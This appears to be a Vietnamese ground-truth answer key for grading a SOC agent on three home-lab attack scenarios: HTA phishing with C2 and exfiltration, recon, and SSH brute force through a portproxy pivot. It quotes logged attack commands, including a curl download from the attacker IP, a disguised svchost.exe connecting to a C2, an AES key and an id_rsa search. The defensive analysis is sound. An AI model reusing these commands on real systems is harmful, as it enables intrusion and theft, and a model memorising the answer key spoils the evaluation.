# 01 — Ground Truth Các Kịch bản Tấn công Trên SOC Home Lab (`Scenario Ground Truth`)

> **Nguồn đối chiếu bắt buộc đã đọc và kiểm chứng:**
> 1. Tài liệu hiện trường thực nghiệm: [Thực hiện kịch bản recon dịch vụ linux app_bruteforce.docx](file:///d:/D/TLCN/soc-home-lab/docker/kich_ban/Thực%20hiện%20kịch%20bản%20recon%20dịch%20vụ%20linux%20app_bruteforce.docx) (nội dung XML đầy đủ).
> 2. Tài liệu phân tích ngày `2026-11-13`: [PHAN-TICH-BA-KICH-BAN.md](file:///d:/D/TLCN/soc-home-lab/docker/analysis/scenarios-2026-11-13/PHAN-TICH-BA-KICH-BAN.md).
> 3. Tài liệu điều tra đối chiếu: [WAZUH_DIEU_TRA_3_KICH_BAN.md](file:///d:/D/TLCN/soc-agent/docs/evaluation/WAZUH_DIEU_TRA_3_KICH_BAN.md).
> 4. Dữ liệu OpenSearch thật tại `https://127.0.0.1:9200` (tách riêng `non-replay` và `location: soc-replay/*`).

---

## 1. Bức tranh Toàn cảnh Dữ liệu Trong OpenSearch (`2026-11-22`)

Trước khi chấm điểm SOC Agent, cần tách bạch rõ **dữ liệu thật từ VM (`non-replay`)** với **dữ liệu phát lại phục vụ đánh giá (`soc-replay/`)**, vì cả hai cùng nằm chung trong index `wazuh-alerts-4.x-*` và `wazuh-archives-4.x-*`:

| Nhóm Index | Tổng Docs | Non-Replay (VM/Live) | Khoảng `@timestamp` Non-Replay | Replay (`soc-replay/*`) | Khoảng `@timestamp` Replay |
|---|---:|---:|---|---:|---|
| **`wazuh-alerts-4.x-*`** | `8,104` | **`4,617`** | `2026-10-25T16:18:45.985Z` .. `2026-11-22T14:33:19.989Z` | **`3,487`** | `2026-11-13T14:12:07.257Z` .. `2026-11-19T04:05:23.110Z` |
| **`wazuh-archives-4.x-*`** | `443,539` | **`242,857`** | `2026-10-26T15:58:06.719Z` .. `2026-11-22T15:21:14.622Z` | **`200,682`** | `2026-11-13T14:11:01.815Z` .. `2026-11-19T04:05:23.110Z` |

> **Cảnh báo cấu trúc thời gian (`utcTime` Clock Skew):**  
> Trên máy `windows01` (`agent.id="005"`), một phần telemetry đầu ngày `2026-11-13` (khoảng `07:36Z–07:50Z` theo `@timestamp` / `timestamp` lúc ingest) vẫn mang `data.win.system.utcTime = "2026-10-30 19:57..20:11"` (lệch ~14 ngày do VM snapshot chưa đồng bộ NTP trước lúc `08:16Z`).  
> Ngoài ra, một số đợt chạy lịch sử ngày `2026-10-29` và `2026-10-30` cũng tồn tại thật trong dữ liệu `non-replay` (ví dụ `CyIAjqEBnSPGCoetK2DR` lúc `2026-10-30T18:08:56.458Z`).

---

## 2. Topology & Bản đồ IP Xác thực Trong Lab (`Verified vs Documented`)

| Máy / Vai trò | IP / Vùng mạng | Wazuh Agent | Đặc điểm quan trọng khi đánh giá SOC Agent |
|---|---|---|---|
| **Kali Attacker** | `10.10.50.25` (External) | Không | IP nguồn thực hiện Phishing HTTP `:8080`, C2 `:4444`/`:11601`, Exfil `:9999`, SOCKS `:1080` |
| **pfSense Firewall / Gateway** | `.1` trên các subnet (`10.10.10.1`, `10.10.20.1` NAT tới `10.10.40.11`, v.v.) | Syslog `172.18.0.1` (`manager 000`) | **Lưu ý đặc biệt:** `10.10.20.1` xuất hiện làm `data.srcip` trong SSH logs của `app` (`10.10.40.11`) khi traffic đi qua NAT/portproxy từ `windows01` — đây là **IP cầu nối/gateway**, không tự động là máy Kali. |
| **Ubuntu Sensor** | `10.10.40.12` (Mgmt LOG) + bridge mirror | `soc` (`003`) | Sensor thu Suricata & Zeek. **`10.10.40.12` là `agent.ip` của máy cảm biến, KHÔNG PHẢI máy nạn nhân hay kẻ tấn công.** |
| **Windows Endpoint (`windows01`)** | `10.10.10.11` (Internal), `10.10.40.10` (Mgmt LOG) | `windows01` (`005`) | Nạn nhân chính ở S1 (`Thanh`) và là bàn đạp thực hiện S2 recon + S3 `netsh portproxy 2222->22`. |
| **Linux App Server (`app`)** | `10.10.20.11` (Server/DMZ), `10.10.40.11` (Mgmt LOG) | `app` (`004`) | Mục tiêu recon ở S2 (`10.10.20.11`) và nạn nhân brute force SSH user `soc` ở S3 (`10.10.40.11`). |

---

## 3. Ground Truth Kịch bản 1 (`S1`) — Phishing HTA, Downloader, C2 & Exfiltration

### 3.1. Mô tả trong tài liệu `.docx` so với Thực tế trong OpenSearch
- **Tài liệu `.docx` mô tả:** Người dùng `Thanh` trên `windows01` mở tệp HTA giả mạo từ `10.10.50.25`, biên dịch `update.cs` -> `update.exe`, mở reverse C2 tới `10.10.50.25:4444`, thực thi `whoami`, `systeminfo`, `powershell` đọc tệp nhạy cảm (`ReadAllBytes` / mã hóa AES) gửi ra `10.10.50.25:9999`. Có thêm kịch bản nhận mail Dovecot (`infacture_admin`).
- **Thực tế có bằng chứng trong OpenSearch (`non-replay`):**
  1. **Đợt lịch sử ngày `2026-10-29` – `2026-10-30` (`> 14 ngày` so với `2026-11-22`):**
     - `10.10.50.25`: `7` alerts (`2ocviKEBiINfTAk6BNC7` @ `2026-10-29T15:02:23.223Z`) và `3,162` archives trên toàn dải non-replay (`MtX0eKEB77y7Zsb9ReY2` @ `2026-10-26T16:03:48.680Z`).
     - Exfil `:9999` (`1` alert `CyIAjqEBnSPGCoetK2DR` @ `2026-10-30T18:08:56.458Z`, `133` archives), C2 `:4444` (`1` alert `_YhGiKEBiINfTAk6IBlV` @ `2026-10-29T15:27:35.755Z`, `2,708` archives), `update.exe` (`209` archives bắt đầu `2026-10-29T14:12:41.918Z`).
     - Đặc điểm quyết định: ở khung `2026-10-30T18:45:00Z`, phần lớn bản ghi kết nối Sysmon EID 3 (`update.exe -> 4444`, `powershell -> 9999`) chỉ nằm ở `wazuh-archives-*` hoặc alert mức `<= 5` (chưa kích rule `>= 10`).
  2. **Đợt tấn công chính ngày `2026-11-13` (`08:18Z–09:08Z`, còn trong cửa sổ 14 ngày tính từ `2026-11-22`):**
     - Thực thi HTA: `C:\Windows\SysWOW64\mshta.exe "C:\Users\Thanh\Desktop\SecurityPatch_KB504991.hta"` lúc `2026-11-13T08:18:19.556Z` (lưu trong `wazuh-archives-4.x-2026.11.13/SPL806EBeQJcZ7Z3hKco`, không tạo alert trong `wazuh-alerts-*`, chi tiết nằm trong `data.win.eventdata.commandLine` nên wildcard `full_log` sẽ không thấy nếu không dùng trường Sysmon).
     - Chuỗi tải xuống và giải mã AES: `cmd.exe /c curl -o C:\Users\Public\a.txt http://10.10.50.25:8080/download/agent.exe` (`0_L806EBeQJcZ7Z3wqen`), tải `agent.enc`, dùng PowerShell AES key `MySecretKey12345` giải mã và chạy `%TEMP%\svchost.exe -connect 10.10.50.25:11601 -ignore-cert -WindowStyle Hidden` (`IvL-06EBeQJcZ7Z3q7ER`, `7_L_06EBeQJcZ7Z3hbTn`).
     - Giai đoạn nối tiếp cùng ngày (`08:50Z–09:08Z`): biên dịch C# SOCKS5 proxy trong RAM nối `10.10.50.25:1080` (`9vMa1KEBeQJcZ7Z3JC-A`), chạy `mshta C:\Users\Public\run.hta`, biên dịch lại `update.exe` và `socks.exe` bằng `csc.exe` (`09:07:49Z–09:07:58Z`, `RvMp1KEBeQJcZ7Z36HWc`, `UvMp1KEBeQJcZ7Z3_HYk`), tạo nhiều alert `T1105` / `T1055` (`rule.level >= 10`).

| Thuộc tính Ground Truth S1 | Giá trị chuẩn để chấm SOC Agent |
|---|---|
| **Attacker IP** | `10.10.50.25` |
| **Victim IP / Host** | `10.10.40.10` (`10.10.10.11`, host `windows01`, agent `005`, user `Thanh`) |
| **Artifact / TTP cốt lõi** | `SecurityPatch_KB504991.hta` (`T1218.005`), `curl.exe` từ `:8080` (`T1105`), `agent.enc` AES decrypt (`T1140`/`T1027`), `svchost.exe -connect 10.10.50.25:11601` (`T1036`/`T1055`/`T1071`), `update.exe` (`:4444`), `:9999`, `socks.exe` (`:1080`) |
| **Lưu ý phân biệt** | Nếu query `10.10.50.25` **không có** `target_timestamp`, sẽ bị trôi sang đợt **`soc-replay/` ngày `2026-11-19`** (`103` alerts / `3,388` archives `soc-replay/`). |

---

## 4. Ground Truth Kịch bản 2 (`S2`) — Trinh sát Linux App (`10.10.20.11`) Từ Windows Endpoint

### 4.1. Thực tế trong `.docx` & OpenSearch (`non-replay`)
- Theo tài liệu `.docx` và dữ liệu OpenSearch ngày `2026-11-13`: trên máy `windows01` (người dùng `Thanh`, đã bị chiếm ở S1), kẻ tấn công thăm dò thông tin dịch vụ Linux App (`10.10.20.11`):
  - Tìm/đọc tệp cấu hình `quan_tri_linux_app.txt` trên Windows (`3` archives, mẫu `yvLX06EBeQJcZ7Z35gN_` @ `2026-11-13T07:38:23.062Z`; cũng xuất hiện `cmd.exe /c type "C:\Program Files\quan_tri_linux_app.txt"` trong `o_Lg06EBeQJcZ7Z3KClW`).
  - Tìm khóa SSH `Get-ChildItem -Path C:\Users\ -Filter 'id_rsa*'` (`z_Lj06EBeQJcZ7Z3XDXk`).
  - Chạy `nmap` trên Windows (`26` archives trên `windows01`, mẫu `pPLg06EBeQJcZ7Z3Qymw` @ `2026-11-13T07:47:30.172Z`), `curl` thăm dò (`44` archives, mẫu `vfLg06EBeQJcZ7Z3aim-` @ `2026-11-13T07:47:37.680Z`), và PowerShell `TcpClient` quét các cổng `22, 80, 443, 3306, 8080, 21, 139, 445` tới `10.10.20.11` (`3fLm06EBeQJcZ7Z3JUSA`).
- **Điểm bẫy kỹ thuật cực lớn khi điều tra S2:**
  1. **Lệch đồng hồ `utcTime` (`~14 ngày`):** Toàn bộ chuỗi sự kiện S2 quanh `2026-11-13T07:36Z–07:50Z` có `@timestamp = 2026-11-13T07:xxZ` nhưng bên trong có `utcTime = 2026-10-30T19:57..20:15Z`. Bất kỳ bộ lọc nào ghi đè `timestamp` bằng `utcTime` trước khi kiểm tra sai số thời gian sẽ **loại bỏ gần hết sự kiện thật của S2**.
  2. **Nhiễu `soc-replay/` trên `10.10.20.11`:** Trong `2026-11-19`, bộ `soc-replay/` chứa lượng lớn Zeek scan liên quan tới `10.10.20.11` (`150+` records) được thu bởi sensor `10.10.40.12` (`agent.id="003"`). Nếu không neo `target_timestamp` vào `2026-11-13`, Agent sẽ chọn nhầm `soc-replay/` `2026-11-19` và gán nhầm sensor `10.10.40.12` làm `victim_ip`.

| Thuộc tính Ground Truth S2 | Giá trị chuẩn để chấm SOC Agent |
|---|---|
| **Host thực hiện recon** | `windows01` (`10.10.10.11` / `10.10.40.10`, agent `005`) |
| **Target Victim của recon** | Linux App Server **`10.10.20.11`** (`10.10.40.11`, agent `004`) |
| **Sensor quan sát mạng** | `10.10.40.12` (agent `003` — không phải victim) |
| **TTP / Artifact cốt lõi** | `T1083`/`T1005` (`dir`, `quan_tri_linux_app.txt`, `id_rsa*`), `T1046`/`T1059.001` (`nmap`, `curl`, PowerShell `TcpClient` quét 8 cổng tới `10.10.20.11`) |

---

## 5. Ground Truth Kịch bản 3 (`S3`) — Windows Portproxy Pivot (`2222->22`) & SSH Brute Force Trên `app`

### 5.1. Hai nửa của Kịch bản 3 và Khoảng trống Liên kết Thực tế
Kịch bản 3 trong `.docx` và dữ liệu `2026-11-13` gồm **2 mảnh ghép trên 2 máy khác nhau**:

1. **Nửa A — Cấu hình Pivot trên `windows01` (`10.10.40.10`, agent `005`):**
   - Trong `.docx`, attacker mở port forward trên `windows01` để Kali đánh qua cổng trung gian `2222` sang SSH `10.10.20.11:22`.
   - Trong OpenSearch (`non-replay`):
     - Lệnh `netsh interface portproxy ... listenport=2222 connectaddress=10.10.20.11 connectport=22` chạy lúc **`2026-11-13T09:21:41.267Z`** -> **chỉ tồn tại trong `wazuh-archives-4.x-2026.11.13`** (`2` archives, mẫu `EPM21KEBeQJcZ7Z3f7Ag` — **`0` alerts**).
     - Lệnh mở firewall `"Pivot 2222"` (`netsh advfirewall`) khớp custom rule `92043` / `100141` (`FvM21KEBeQJcZ7Z3mrB4`), còn trên `windows01` lúc `09:02Z` đã có lệnh `netstat -an | findstr 2222`.
2. **Nửa B — SSH Brute Force & Đăng nhập Thành công trên `app` (`10.10.40.11`, agent `004`):**
   - Trong OpenSearch (`non-replay` ngày `2026-11-13`, `07:37Z–09:30Z`): có **`80` alerts** (trên tổng `261` archives) từ **`data.srcip = "10.10.20.1"`** (mẫu đầu `pvHW06EBeQJcZ7Z3vP9I` @ `07:37:02Z`) nhắm vào tài khoản **`soc`** trên máy `app` (`10.10.40.11`).
   - Cụm tấn công rõ nét gồm:
     - `08:41:10Z`: `sshd: authentication success` (`TfMR1KEBeQJcZ7Z3bwoj`).
     - `08:57:04Z–08:57:08Z`: chuỗi `sshd`/`PAM authentication failed` + `Accepted password` / `sshd: authentication success` (`uvMg1KEBeQJcZ7Z3DEuu`, Rule `"Multiple authentication failures followed by a success"`, T1078).
     - `09:12Z`, `09:22:13Z–09:22:29Z` (cụm kích hoạt brute force critical `WvM31KEBeQJcZ7Z3F7R8` & login session opened `zfM31KEBeQJcZ7Z3M7Tn`), `09:28:26Z–09:30:12Z` (liên tiếp failed + `multiple auth failures followed by success`).
- **Điểm đánh giá then chốt của S3:** Khi điều tra từ IOC **`10.10.20.1`** quanh `08:57:06Z` hoặc `09:22Z`, `10.10.20.1` là IP gateway/NAT nội bộ nhìn thấy ở phía `app`. Một SOC Agent toàn diện cần nhận ra `10.10.20.1` chỉ là peer quan sát từ phía SSH server, hoặc liên hệ được tới hành vi `portproxy 2222->22` trên `windows01` khi tìm nguyên nhân gốc (lateral pivot).

| Thuộc tính Ground Truth S3 | Giá trị chuẩn để chấm SOC Agent |
|---|---|
| **Src IP thấy trên `app`** | `10.10.20.1` (gateway/NAT; không tự mặc định là máy attacker gốc Kali `10.10.50.25`) |
| **Victim SSH Server** | `app` (`10.10.40.11` / `10.10.20.11`, agent `004`) |
| **Tài khoản bị tấn công / chiếm** | **`soc`** |
| **Pivot Host trung gian** | `windows01` (`10.10.40.10`, agent `005`: `netsh portproxy 2222 -> 10.10.20.11:22`) |
| **TTP cốt lõi** | `T1110` / `T1110.001` (SSH brute force / Hydra), `T1078` (nhiều lần sai nối tiếp bởi đăng nhập thành công trên `soc`), `T1090` (Port Forwarding / `netsh portproxy` trên Windows) |
